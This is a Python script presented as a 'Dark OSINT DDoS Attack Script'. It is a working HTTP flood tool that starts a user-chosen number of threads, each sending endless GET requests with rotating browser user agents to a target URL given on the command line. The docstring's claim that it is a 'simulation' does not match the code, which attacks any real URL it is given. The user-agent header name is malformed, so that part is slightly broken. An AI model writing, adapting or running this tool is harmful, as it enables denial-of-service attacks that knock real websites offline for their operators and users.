#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Dark OSINT DDoS Attack Script
Author: Black
Description: This script performs a DDoS attack simulation using Dark OSINT techniques.
"""

import threading
import requests
import random
import time
import sys

# User agents list for request header randomization
user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)"
    " Chrome/58.0.3029.110 Safari/537.3",
    "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko)"
    " Chrome/47.0.2526.111 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_11_6) AppleWebKit/537.36 (KHTML, like Gecko)"
    " Chrome/53.0.2785.143 Safari/537.36",
    # Add more user agents if needed
]

def attack(target_url, thread_id):
    """
    Function to perform HTTP GET requests to the target URL with randomized headers.
    """
    while True:
        try:
            headers = {
                "User  -Agent": random.choice(user_agents),
                "Accept-Language": "en-US,en;q=0.9",
                "Referer": target_url,
            }
            response = requests.get(target_url, headers=headers, timeout=5)
            print(f"[Thread-{thread_id}] Sent request to {target_url} - Status Code: {response.status_code}")
        except requests.exceptions.RequestException as e:
            print(f"[Thread-{thread_id}] Error: {e}")
        time.sleep(0.1)  # Adjust delay to control request rate

def main():
    print('''
  ____ ____        _   _   _             _
 / ___/ ___|      / \ | |_| |_ __ _  ___| | __
| |  | |   _____ / _ \| __| __/ _` |/ __| |/ /
| |__| |__|_____/ ___ \ |_| || (_| | (__|   <
 \____\____|   /_/   \_\__|\__\__,_|\___|_|\_\\
Python3 version 1.1
''')

    if len(sys.argv) != 3:
        print("Usage: python3 ddos_dark_osint.py <target_url> <number_of_threads>")
        sys.exit(1)

    target_url = sys.argv[1]
    try:
        num_threads = int(sys.argv[2])
    except ValueError:
        print("Number of threads must be an integer.")
        sys.exit(1)

    print(f"Starting Dark OSINT DDoS attack on {target_url} with {num_threads} threads...")

    threads = []
    for i in range(num_threads):
        t = threading.Thread(target=attack, args=(target_url, i+1))
        t.daemon = True
        threads.append(t)
        t.start()

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\nAttack stopped by user.")
        sys.exit(0)

if __name__ == "__main__":
    main()
